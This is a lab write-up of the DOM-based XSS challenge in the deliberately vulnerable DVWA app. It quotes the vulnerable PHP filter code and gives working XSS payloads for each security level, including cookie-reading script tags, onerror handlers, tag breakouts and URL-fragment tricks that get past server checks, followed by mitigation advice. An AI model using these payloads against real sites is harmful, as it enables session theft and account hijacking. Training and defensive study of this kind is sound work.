# DVWA - DOM-Based XSS

## Description

**Vulnerability:** DOM-Based Cross-Site Scripting
**Impact:** The injection happens entirely in the browser — client-side JavaScript writes attacker-controlled input (`document.location` / the `default` parameter) into the DOM without encoding, so no server reflection is needed.

Full vulnerable source for each level is in [`./source/`](./source/). *(Code-only writeup — no screenshots.)*

The page reads the `default` query parameter in JavaScript and injects it into the language `<select>`.

---

## LOW Security Level

No protection at all ([`source/low.php`](./source/low.php)):

```php
# No protections, anything goes
```

The client script drops `default` straight into the DOM. Break out of the `<option>`/`<select>` and inject a script:

```
?default=<script>alert(document.cookie)</script>
```

Because it is DOM-based, place the payload after `#` to keep it client-side only:

```
?default=English#<img src=x onerror=alert(1)>
```

---

## MEDIUM Security Level

A server-side blacklist rejects anything containing `<script` ([`source/medium.php`](./source/medium.php)):

```php
if (stripos ($default, "<script") !== false) {
    header ("location: ?default=English");
    exit;
}
```

Avoid the `script` tag and break out of the existing `<select>` tag with an event handler:

```
?default=English</option></select><img src=x onerror=alert(1)>
```

---

## HIGH Security Level

A server-side **allow-list** restricts `default` to four known languages ([`source/high.php`](./source/high.php)):

```php
switch ($_GET['default']) {
    case "French": case "English": case "German": case "Spanish":
        break;
    default:
        header ("location: ?default=English"); exit;
}
```

The server check is robust — but DOM XSS lives client-side. Anything placed after the URL `#` fragment is **not sent to the server**, so the allow-list never sees it while the client JS may still read `document.location.href`:

```
?default=German#<script>alert(1)</script>
```

(Exploitability here depends on exactly how the client script parses the URL; the fragment is the key idea.)

---

## Mitigation

- Treat `location`, `document.URL`, `referrer` etc. as untrusted in client code.
- Write user data with safe DOM APIs (`textContent`, not `innerHTML`); encode for the sink context.
- Server-side allow-lists do **not** stop fragment-based DOM XSS — fix it in the JavaScript.

## Resources

- https://owasp.org/www-community/attacks/DOM_Based_XSS
- https://portswigger.net/web-security/cross-site-scripting/dom-based
- https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html
